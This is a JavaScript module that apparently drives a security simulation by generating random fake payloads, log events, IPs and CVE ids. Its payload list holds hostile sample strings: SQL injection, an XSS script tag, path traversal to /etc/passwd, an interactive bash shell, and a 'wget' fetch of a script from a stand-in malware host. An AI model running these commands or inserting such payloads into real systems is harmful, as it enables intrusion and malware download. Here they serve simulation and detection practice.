/**
 * Attack Generator - Generates realistic fake security data
 * Powers the autonomous simulation engine
 */

class AttackGenerator {
    constructor() {
        this.maliciousPayloads = [
            "' OR '1'='1",
            "<script>alert('pwned')</script>",
            "/bin/bash -i",
            "../../../etc/passwd",
            "eval(base64_decode(...))",
            "UNION SELECT * FROM credit_cards",
            "javascript:void(0)",
            "wget http://malware.site/bot.sh"
        ];

        this.normalPayloads = [
            "GET /index.html",
            "POST /login",
            "GET /images/logo.png",
            "API request: { user_id: 123 }",
            "Search: 'firewall configuration'",
            "User update: { name: 'Alice' }"
        ];

        this.logEvents = [
            "USER_LOGIN_SUCCESS",
            "USER_LOGIN_FAILED",
            "FILE_ACCESS_GRANTED",
            "FILE_ACCESS_DENIED",
            "CONFIG_UPDATED",
            "SERVICE_RESTART",
            "CONNECTION_ESTABLISHED"
        ];

        this.users = ["admin", "root", "system", "alice", "bob", "guest", "service_account"];

        this.threatTypes = ["SQL_INJECTION", "XSS", "RCE", "BRUTE_FORCE", "MALWARE_DOWNLOAD"];
    }

    getRandomIP() {
        return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
    }

    getRandomPayload(maliciousProbability = 0.2) {
        if (Math.random() < maliciousProbability) {
            const payload = this.maliciousPayloads[Math.floor(Math.random() * this.maliciousPayloads.length)];
            return {
                content: payload,
                isMalicious: true,
                type: this.threatTypes[Math.floor(Math.random() * this.threatTypes.length)]
            };
        }
        return {
            content: this.normalPayloads[Math.floor(Math.random() * this.normalPayloads.length)],
            isMalicious: false
        };
    }

    getRandomLog() {
        const isError = Math.random() < 0.1;
        return {
            event: this.logEvents[Math.floor(Math.random() * this.logEvents.length)],
            user: this.users[Math.floor(Math.random() * this.users.length)],
            details: isError ? { error: "Access Denied", code: 403 } : { status: "OK" }
        };
    }

    getRandomVulnerability() {
        return `CVE-202${Math.floor(Math.random() * 6)}-${Math.floor(Math.random() * 9000) + 1000}`;
    }
}

module.exports = new AttackGenerator();
